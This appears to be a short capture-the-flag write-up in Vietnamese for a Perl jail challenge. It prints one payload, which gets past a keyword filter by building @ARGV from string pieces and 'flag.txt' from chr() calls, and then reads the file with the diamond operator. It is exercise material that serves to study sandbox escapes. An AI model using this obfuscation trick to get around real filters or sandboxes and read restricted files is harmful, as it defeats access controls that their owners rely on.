Payload:

```perl
@{q(AR).q(GV)}=(chr(102).chr(108).chr(97).chr(103).chr(46).chr(116).chr(120).chr(116));print<>
```

Ý tưởng: đây là Perl jail, né filter bằng `q(AR).q(GV)` để set `@ARGV`, dựng `flag.txt` bằng `chr(...)`, rồi dùng diamond operator `<>` để Perl tự đọc file.